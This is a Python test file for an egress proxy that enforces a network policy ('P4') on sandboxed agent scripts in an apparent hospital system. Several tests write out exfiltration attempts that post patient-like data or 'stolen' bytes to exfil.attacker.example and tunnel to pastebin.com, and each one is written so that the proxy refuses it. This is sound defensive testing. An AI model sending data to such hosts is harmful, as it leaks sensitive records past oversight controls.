"""P4 at the network layer: the egress proxy asks the PEP, and scripts can only leave through it.

Here everything runs on 127.0.0.1 and the proxy's resolver maps the hospital
host names to a local origin server. The container topology that removes any
other route out (an internal Docker network) is exercised by `make e2e`.
"""
from __future__ import annotations

import json
import socket
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from conftest import TOKENS

from policyc.audit import entries
from policyc.egress import EgressProxy, pdp_client
from policyc.sandbox import run_code


class _Origin(BaseHTTPRequestHandler):
    hits: list[str] = []

    def log_message(self, *args) -> None:
        return

    def do_GET(self) -> None:  # noqa: N802
        _Origin.hits.append(self.headers["Host"] + self.path)
        raw = json.dumps({"resourceType": "Patient", "id": "1001"}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    do_POST = do_GET


def _start(server) -> int:
    threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()
    return server.server_address[1]


@pytest.fixture
def net(harness):
    _Origin.hits = []
    origin = ThreadingHTTPServer(("127.0.0.1", 0), _Origin)
    origin_port = _start(origin)
    resolve = {"fhir.shfela.internal": "127.0.0.1", "labs.shfela.internal": "127.0.0.1"}
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(harness.base, TOKENS["proxy"]),
                        resolve=lambda h: resolve.get(h.lower(), "192.0.2.1"))  # TEST-NET: never reached
    proxy_port = _start(proxy)
    yield {"harness": harness, "proxy": f"127.0.0.1:{proxy_port}", "origin_port": origin_port}
    for s in (proxy, origin):
        s.shutdown()
        s.server_close()


def _get(net, url: str, data: bytes | None = None) -> tuple[int, dict]:
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://{net['proxy']}"}))
    try:
        with opener.open(urllib.request.Request(url, data=data), timeout=10) as resp:
            return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def test_allowlisted_host_is_reachable_through_the_proxy(net):
    code, body = _get(net, f"http://fhir.shfela.internal:{net['origin_port']}/Patient/1001")
    assert (code, body["resourceType"]) == (200, "Patient")
    assert _Origin.hits == [f"fhir.shfela.internal:{net['origin_port']}/Patient/1001"]


def test_other_hosts_are_refused_before_any_connection(net):
    code, body = _get(net, "http://exfil.attacker.example/upload", data=b"name=...&id=...")
    assert code == 403 and body["denied_by"][0]["control"] == "P4"
    assert _Origin.hits == []


def test_tls_connect_to_other_hosts_is_refused(net):
    host, port = net["proxy"].split(":")
    with socket.create_connection((host, int(port)), timeout=5) as s:
        s.sendall(b"CONNECT pastebin.com:443 HTTP/1.1\r\nHost: pastebin.com:443\r\n\r\n")
        assert s.recv(4096).startswith(b"HTTP/1.1 403 Forbidden")


def test_proxy_decisions_land_in_the_same_audit_chain(net):
    _get(net, f"http://fhir.shfela.internal:{net['origin_port']}/x")
    _get(net, "http://exfil.attacker.example/")
    calls = [(e["tool"], e["via"], e["args"]["host"], e["decision"])
             for e in entries(net["harness"].audit_path) if e["event"] == "tool.call"]
    assert calls == [("net.connect", "egress-proxy", "fhir.shfela.internal", "allow"),
                     ("net.connect", "egress-proxy", "exfil.attacker.example", "deny")]


def test_proxy_fails_closed_when_the_pdp_is_unreachable():
    dead = socket.socket()
    dead.bind(("127.0.0.1", 0))
    port = dead.getsockname()[1]
    dead.close()  # nothing listens here any more
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(f"http://127.0.0.1:{port}", "x"))
    proxy_port = _start(proxy)
    try:
        code, body = _get({"proxy": f"127.0.0.1:{proxy_port}"}, "http://fhir.shfela.internal/")
        assert code == 403 and "failing closed" in body["error"]
    finally:
        proxy.shutdown()
        proxy.server_close()


def test_sandboxed_script_uses_the_proxy_for_both_outcomes(net):
    sid = net["harness"].session()
    script = f"""
import urllib.request, urllib.error
print(urllib.request.urlopen("http://fhir.shfela.internal:{net['origin_port']}/Patient/1001").read().decode())
try:
    urllib.request.urlopen("http://exfil.attacker.example/upload", data=b"stolen")
except urllib.error.HTTPError as e:
    print("blocked", e.code, e.read().decode())
"""
    out = run_code(script, sid, net["proxy"])
    assert out["exit"] == 0, out
    assert '"resourceType": "Patient"' in out["stdout"]
    assert "blocked 403" in out["stdout"] and '"control": "P4"' in out["stdout"]
    sessions = {e["session"] for e in entries(net["harness"].audit_path) if e.get("tool") == "net.connect"}
    assert sessions == {sid}  # proxy decisions are attributed to the agent session that ran the script
